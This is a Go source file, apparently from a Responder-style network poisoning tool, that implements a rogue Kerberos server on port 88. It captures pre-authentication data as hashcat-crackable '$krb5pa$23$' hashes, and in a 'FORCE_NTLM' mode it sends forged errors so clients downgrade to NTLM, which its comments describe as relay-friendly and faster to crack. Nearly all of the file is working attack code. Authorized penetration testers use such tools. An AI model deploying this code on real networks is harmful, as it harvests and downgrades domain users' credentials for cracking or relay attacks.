package server

import (
	"encoding/asn1"
	"encoding/binary"
	"encoding/hex"
	"fmt"
	"io"
	"net"
	"time"

	"go-responder/internal/core"
)

// Kerberos error codes (RFC 4120 §7.5.9).
const (
	kdcErrPreauthRequired = 25
	kdcErrEtypeNosupp     = 14
)

const (
	asReqTag  = 10
	tgsReqTag = 12
)

func ServeKerberos(ifaceIP net.IP) {
	go serveKerberosTCP(ifaceIP)
	serveKerberosUDP(ifaceIP)
}

func serveKerberosUDP(ifaceIP net.IP) {
	conn, err := net.ListenPacket("udp4", fmt.Sprintf("%s:88", ifaceIP))
	if err != nil {
		core.LogError("Kerberos UDP listen :88 - %v (need root?)", err)
		return
	}
	defer conn.Close()
	core.LogInfo("Kerberos listening on %s:88 (UDP+TCP)", ifaceIP)

	buf := make([]byte, 4096)
	for {
		n, src, err := conn.ReadFrom(buf)
		if err != nil {
			continue
		}
		pkt := make([]byte, n)
		copy(pkt, buf[:n])
		go handleKerberosPacket(pkt, src, func(resp []byte) {
			conn.WriteTo(resp, src)
		})
	}
}

func serveKerberosTCP(ifaceIP net.IP) {
	ln, err := net.Listen("tcp4", fmt.Sprintf("%s:88", ifaceIP))
	if err != nil {
		core.LogError("Kerberos TCP listen :88 - %v (need root?)", err)
		return
	}
	for {
		c, err := ln.Accept()
		if err != nil {
			continue
		}
		go func(c net.Conn) {
			defer c.Close()
			c.SetDeadline(time.Now().Add(10 * time.Second))
			lenBuf := make([]byte, 4)
			if _, err := io.ReadFull(c, lenBuf); err != nil {
				return
			}
			pktLen := binary.BigEndian.Uint32(lenBuf)
			if pktLen > 65536 {
				return
			}
			pkt := make([]byte, pktLen)
			if _, err := io.ReadFull(c, pkt); err != nil {
				return
			}
			handleKerberosPacket(pkt, c.RemoteAddr(), func(resp []byte) {
				lenBuf := make([]byte, 4)
				binary.BigEndian.PutUint32(lenBuf, uint32(len(resp)))
				c.Write(lenBuf)
				c.Write(resp)
			})
		}(c)
	}
}

func handleKerberosPacket(pkt []byte, src net.Addr, reply func([]byte)) {
	if len(pkt) < 4 {
		return
	}

	data := pkt
	if data[0] == 0x30 {
		var raw asn1.RawValue
		if _, err := asn1.Unmarshal(data, &raw); err != nil {
			return
		}
		data = raw.Bytes
	}

	if len(data) < 2 {
		return
	}
	appTag := data[0] & 0x1F
	if appTag != asReqTag && appTag != tgsReqTag {
		core.LogVerbose("Kerberos: unexpected tag %d from %s", appTag, src)
		return
	}

	msgType := "AS-REQ"
	if appTag == tgsReqTag {
		msgType = "TGS-REQ"
	}

	var appRaw asn1.RawValue
	if _, err := asn1.Unmarshal(data, &appRaw); err != nil {
		core.LogVerbose("Kerberos: failed to parse APPLICATION tag from %s: %v", src, err)
		return
	}

	principal, realm, paData := parseKDCReq(appRaw.Bytes)

	if principal != "" {
		core.LogVerbose("Kerberos: %s from %s - realm=%s principal=%s", msgType, src, realm, principal)
	} else {
		core.LogVerbose("Kerberos: %s from %s (could not extract principal)", msgType, src)
	}

	// FORCE_NTLM mode: refuse every AS-REQ with KDC_ERR_ETYPE_NOSUPP so the
	// client abandons Kerberos and falls back to NTLM, which our SMB/HTTP/
	// etc. servers then capture as NetNTLMv2 (relay-friendly, faster to
	// crack than a Kerberos AS-REP/AS-REQ hash).
	if core.KerberosForceNTLM && appTag == asReqTag && reply != nil {
		if realm == "" {
			realm = core.SessionDomain
		}
		reply(buildKRBError(kdcErrEtypeNosupp, realm))
		core.LogVerbose("Kerberos: sent KDC_ERR_ETYPE_NOSUPP to %s - forcing NTLM fallback", src)
		return
	}

	srcStr := ""
	if src != nil {
		srcStr = src.String()
	}
	for _, pad := range paData {
		if pad.paType == 2 && len(pad.value) > 0 {
			etype, cipher, ok := parseEncryptedData(pad.value)
			if !ok {
				// Not a DER EncryptedData blob (test vector or odd client):
				// fall back to hashing the raw value.
				etype, cipher = 23, pad.value
			}
			if etype != 23 {
				// Only RC4-HMAC (etype 23) can be expressed in the hashcat
				// "$krb5pa$23$..." format we produce.
				core.LogVerbose("Kerberos: PA-ENC-TIMESTAMP etype %d unsupported (only etype 23 is hashed)", etype)
				continue
			}
			hash := fmt.Sprintf("$krb5pa$23$%s$%s$%s", principal, realm, hex.EncodeToString(cipher))
			core.SaveCapture("Kerberos", srcStr, principal, realm, "KRB5PA", hash)
		}
	}
	if len(paData) == 0 && principal != "" {
		core.SaveCapture("Kerberos", srcStr, principal, realm, msgType, principal)
	}
}

// parseEncryptedData decodes a DER EncryptedData (RFC 4120 §5.2.9) as found in
// the PA-ENC-TIMESTAMP pre-auth data and returns its etype and ciphertext.
func parseEncryptedData(data []byte) (etype int, cipher []byte, ok bool) {
	var seq asn1.RawValue
	if _, err := asn1.Unmarshal(data, &seq); err != nil ||
		seq.Class != asn1.ClassUniversal || seq.Tag != asn1.TagSequence {
		return 0, nil, false
	}
	body := seq.Bytes
	for len(body) > 0 {
		var f asn1.RawValue
		rest, err := asn1.Unmarshal(body, &f)
		if err != nil {
			break
		}
		body = rest
		if f.Class != asn1.ClassContextSpecific {
			continue
		}
		switch f.Tag {
		case 0: // etype
			var n int
			if _, err := asn1.Unmarshal(f.Bytes, &n); err == nil {
				etype = n
			}
		case 2: // cipher
			var b []byte
			if _, err := asn1.Unmarshal(f.Bytes, &b); err == nil {
				cipher = b
			}
		}
	}
	return etype, cipher, len(cipher) > 0
}

// buildKRBError builds a minimal KRB-ERROR message (RFC 4120 §5.9.1),
// APPLICATION tag 30, with only the fields clients actually need to accept
// it: pvno, msg-type, stime/susec, error-code, realm and sname. Reuses the
// generic BER/DER TLV helpers from snmp.go.
func buildKRBError(errorCode int, realm string) []byte {
	now := time.Now().UTC()
	timeStr := now.Format("20060102150405") + "Z"
	susec := now.Nanosecond() / 1000

	pvno := berTLV(0xa0, berInt(5))
	msgType := berTLV(0xa1, berInt(30))
	stime := berTLV(0xa4, berTLV(0x18, []byte(timeStr))) // KerberosTime = GeneralizedTime
	susecField := berTLV(0xa5, berInt(int64(susec)))
	errField := berTLV(0xa6, berInt(int64(errorCode)))
	realmField := berTLV(0xa9, berTLV(0x1b, []byte(realm))) // Realm = GeneralString

	nameStringSeq := berSeq(
		berTLV(0x1b, []byte("krbtgt")),
		berTLV(0x1b, []byte(realm)),
	)
	principalSeq := berSeq(
		berTLV(0xa0, berInt(2)), // name-type: KRB_NT_SRV_INST
		berTLV(0xa1, nameStringSeq),
	)
	snameField := berTLV(0xaa, principalSeq)

	inner := concat(pvno, msgType, stime, susecField, errField, realmField, snameField)
	return berTLV(0x7e, berSeq(inner)) // [APPLICATION 30] SEQUENCE
}

type paDataEntry struct {
	paType int
	value  []byte
}

func parseKDCReq(body []byte) (principal, realm string, paData []paDataEntry) {
	var seq asn1.RawValue
	rest, err := asn1.Unmarshal(body, &seq)
	if err != nil || seq.Class != asn1.ClassUniversal || seq.Tag != asn1.TagSequence {
		rest = body
		_ = rest
	}

	data := seq.Bytes
	if len(data) == 0 {
		data = body
	}

	for len(data) > 2 {
		var field asn1.RawValue
		rest, err := asn1.Unmarshal(data, &field)
		if err != nil {
			break
		}
		data = rest

		if field.Class != asn1.ClassContextSpecific {
			continue
		}

		switch field.Tag {
		case 3:
			paData = parsePAData(field.Bytes)
		case 4:
			principal, realm = parseReqBody(field.Bytes)
		}
	}
	return
}

func parsePAData(data []byte) []paDataEntry {
	var entries []paDataEntry
	var seq asn1.RawValue
	if _, err := asn1.Unmarshal(data, &seq); err != nil {
		return nil
	}
	seqData := seq.Bytes
	for len(seqData) > 0 {
		var item asn1.RawValue
		rest, err := asn1.Unmarshal(seqData, &item)
		if err != nil {
			break
		}
		seqData = rest
		entry := paDataEntry{}
		itemData := item.Bytes
		for len(itemData) > 0 {
			var f asn1.RawValue
			r, err := asn1.Unmarshal(itemData, &f)
			if err != nil {
				break
			}
			itemData = r
			if f.Class == asn1.ClassContextSpecific {
				switch f.Tag {
				case 1:
					var n int
					asn1.Unmarshal(f.Bytes, &n)
					entry.paType = n
				case 2:
					var b []byte
					asn1.Unmarshal(f.Bytes, &b)
					entry.value = b
				}
			}
		}
		if entry.paType != 0 {
			entries = append(entries, entry)
		}
	}
	return entries
}

func parseReqBody(data []byte) (principal, realm string) {
	var seq asn1.RawValue
	if _, err := asn1.Unmarshal(data, &seq); err != nil {
		return
	}
	body := seq.Bytes
	for len(body) > 0 {
		var f asn1.RawValue
		rest, err := asn1.Unmarshal(body, &f)
		if err != nil {
			break
		}
		body = rest
		if f.Class != asn1.ClassContextSpecific {
			continue
		}
		switch f.Tag {
		case 7:
			var s string
			asn1.Unmarshal(f.Bytes, &s)
			realm = s
		case 8:
			principal = parsePrincipalName(f.Bytes)
		}
	}
	return
}

func parsePrincipalName(data []byte) string {
	var seq asn1.RawValue
	if _, err := asn1.Unmarshal(data, &seq); err != nil {
		return ""
	}
	seqData := seq.Bytes
	for len(seqData) > 0 {
		var f asn1.RawValue
		rest, err := asn1.Unmarshal(seqData, &f)
		if err != nil {
			break
		}
		seqData = rest
		if f.Class == asn1.ClassContextSpecific && f.Tag == 1 {
			var names asn1.RawValue
			if _, err := asn1.Unmarshal(f.Bytes, &names); err != nil {
				break
			}
			nameData := names.Bytes
			var parts []string
			for len(nameData) > 0 {
				var s string
				rest, err := asn1.Unmarshal(nameData, &s)
				if err != nil {
					break
				}
				nameData = rest
				parts = append(parts, s)
			}
			if len(parts) > 0 {
				result := parts[0]
				for i := 1; i < len(parts); i++ {
					result += "/" + parts[i]
				}
				return result
			}
		}
	}
	return ""
}
